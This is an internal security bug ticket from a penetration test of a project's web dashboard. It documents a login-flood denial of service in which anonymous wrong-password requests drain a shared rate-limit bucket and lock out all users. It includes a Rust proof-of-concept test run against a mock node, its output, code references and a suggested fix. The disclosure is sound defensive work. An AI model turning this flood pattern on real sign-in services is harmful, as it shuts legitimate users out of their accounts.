---
# wf-jo9p
title: 'fix(web): anyone who can reach the dashboard keeps every account from signing in'
status: todo
type: bug
priority: critical
tags:
    - type::security
    - found-by::pentest
    - area::web
created_at: 2026-12-31T11:56:16Z
updated_at: 2026-12-31T11:56:16Z
---


**Attacker:** an outsider with no account, no certificate and no cookie, who can reach the web dashboard's sign-in endpoint (`POST /api/login`). Nothing else: no user name, no password, no token. Any user name works, so the per-account lockout never engages. The deployed dashboard is in login mode and published on the internet through the Cloudflare Tunnel (`nix/machines/wayfinder-ca/common.nix:118-145`), which is why this bean is `critical` under the penetration-tester's rule that a finding is critical when its PoC would work against a surface the deployed dashboard exposes. On its own merits it is a bounded denial of service (`normal`). The PoC was not run against the deployed dashboard; see Limits.

**Impact:** while the attacker sends a little more than one wrong login a second, nobody signs in through the dashboard. Administrators and viewers alike get "too many login attempts from this source; wait before retrying" for the right password. The attack runs for as long as the attacker wants, at a cost of one small HTTP POST a second. The operator's way back is the provider host's own seed (`wayfinderctl` at the self-key tier), or a `.wfauth` file if they kept one.

The reason: the dashboard makes every sign-in on the browser's behalf from its own process, over a fresh anonymous connection to the provider (`bins/wayfinder-web/src/session.rs:393-404`). The provider rate-limits `AuthenticateUser` per *source IP* (`libs/wayfinder-server/src/transport.rs:1293-1296`, bucket of 5, refill 1/s at `:204,219`). So every visitor to the dashboard spends one bucket, the dashboard's address (on the deployed CA, `127.0.0.1`, `common.nix:190`). The dashboard has no limit of its own before it spends that bucket (`bins/wayfinder-web/src/api.rs:96-130` checks nothing about the caller), and it cannot tell visitors apart when it spends it. The doc comment at `transport.rs:193-203` says this sharing is the case it was sized for: the whole dashboard's sign-in wave. What it does not cover is that one visitor can spend the whole wave.

**Proof of concept:** run against `2257e3d`, against the dashboard's real router in login mode over the mock login node. That node is the real `wayfinder-server` TLS listener (`serve_tls_server_with_vpn`, `bins/wayfinder-web/src/mock.rs:1111-1116`) with its default limits, and is its own CA, as the deployed one is. Save as `bins/wayfinder-web/tests/pentest_poc_scratch.rs`, then run `cargo nextest run -p wayfinder-web --features mock-node --test pentest_poc_scratch --no-capture`:

```rust
//! SCRATCH PoC — not committed.
#![allow(clippy::unwrap_used, clippy::expect_used)]
mod common;

use axum::body::Body;
use axum::http::Request;
use http_body_util::BodyExt;
use tower::ServiceExt;
use wayfinder_web::mock::{MOCK_ADMIN_USER, MOCK_PASSWORD};

async fn login(app: &axum::Router, user: &str, pw: &str) -> (u16, String) {
    let req = Request::post("/api/login")
        .header("content-type", "application/x-www-form-urlencoded")
        .header("accept", "application/json")
        .body(Body::from(format!("username={user}&password={pw}&totp_code=")))
        .unwrap();
    let resp = app.clone().oneshot(req).await.unwrap();
    let status = resp.status().as_u16();
    let body = resp.into_body().collect().await.unwrap().to_bytes();
    (status, String::from_utf8_lossy(&body).into_owned())
}

#[tokio::test]
async fn poc_anonymous_login_flood_shuts_everyone_out_of_the_dashboard() {
    let app = common::login_router().await;
    // Attacker: no cookie, no account. Random user names, so no account is
    // locked and nothing per-account stops them.
    for i in 0..6 {
        let (s, b) = login(&app, &format!("nobody{i}"), "x").await;
        println!("attacker #{i}: {s} {b}");
    }
    // The admin, with the right password, immediately after.
    let (s, b) = login(&app, MOCK_ADMIN_USER, MOCK_PASSWORD).await;
    println!("admin, right password, after the burst: {s} {b}");
    // Attacker keeps going at ~1.25/s for 13 s; admin tries every 1.6 s.
    let mut admin_ok = 0;
    let mut admin_refused = 0;
    for tick in 0..16u32 {
        tokio::time::sleep(std::time::Duration::from_millis(800)).await;
        let _ = login(&app, &format!("flood{tick}"), "x").await;
        if tick % 2 == 1 {
            let (s, b) = login(&app, MOCK_ADMIN_USER, MOCK_PASSWORD).await;
            if b.contains("LoggedIn") { admin_ok += 1 } else { admin_refused += 1 }
            println!("t={:>4}ms admin: {s} {}", (tick + 1) * 800, &b[..b.len().min(120)]);
        }
    }
    println!("admin sign-ins during the flood: {admin_ok} accepted, {admin_refused} refused");
}
```

Output (trimmed):

```
attacker #0: 200 "Denied"
...
attacker #4: 200 "Denied"
attacker #5: 500 ServerError|asking the provider to authenticate this login: server error: too many login attempts from this source; wait before retrying
admin, right password, after the burst: 500 ServerError|asking the provider to authenticate this login: server error: too many login attempts from this source; wait before retrying
t=1600ms admin: 500 ServerError|asking the provider to authenticate this login: server error: too many login attempts from this source; wait
...
t=12800ms admin: 500 ServerError|asking the provider to authenticate this login: server error: too many login attempts from this source; wait
admin sign-ins during the flood: 0 accepted, 8 refused
```

Without the flood, the same `login(MOCK_ADMIN_USER, MOCK_PASSWORD)` returns `LoggedIn` (`tests/session.rs`'s `a_login_yields_a_session_the_node_accepts`).

**Why it works:**
- `bins/wayfinder-web/src/session.rs:393-404`: each sign-in opens a new anonymous connection from the dashboard process, so the provider sees the dashboard's address and nothing of the visitor's.
- `libs/wayfinder-server/src/transport.rs:1285-1296`: an enrollment-tier `AuthenticateUser` spends the per-source login bucket (`LOGIN_BURST = 5`, `LOGIN_REFILL_PER_SEC = 1`, `:204,219`) and is refused once it is empty, whether the password is right or not.
- `bins/wayfinder-web/src/api.rs:96-130`: `login` forwards every call, with no limit of its own per visitor. `same_origin_only` and `known_host_only` (`server.rs:340-395`) stop a forged browser request, not a script that sets its own `Host` and sends no `Origin`.

**Limits:**
- Not run against `dash.wayfndr.dev` or any deployed system (rules of engagement). Cloudflare in front of the deployed dashboard may rate-limit or challenge at its edge. Nothing in this repository configures that (`infra/` has no rate-limit rule that I found), so I have not counted on it in either direction.
- The PoC drives the router in-process. Over a real socket each request also costs a TCP connection, which changes nothing here: the dashboard's own listener has no per-client limit either.
- Not tried: the same shape against `/api/begin_registration` and `/api/complete_registration`, which spend the per-source registration bucket (5 burst, one per 2 s, `transport.rs:229-241`) from the same dashboard address. By the code it should shut invitees out the same way. Also not tried: whether a fast enough flood drains the per-source *connection* bucket (20 burst, 2/s, `:258-264`), which would also refuse the dashboard's credentialed session connections and `.wfauth` sign-ins when they reconnect.
- With known user names the attacker can also lock those accounts for 900 s per 5 attempts (`users/store.rs:128-132`). I did not file that separately; it is the per-account lockout working as designed 06 §5.2 asked, and this finding needs no user name.

**Suggested owner:** security-engineer (`libs/wayfinder-server` transport limits, and the dashboard's sign-in path in `bins/wayfinder-web`). One direction, for the owner to judge: the dashboard limits sign-ins per visitor (by peer address, or the forwarded client address from a proxy the operator names) before it spends the provider's shared bucket, so one visitor cannot spend the others' share.
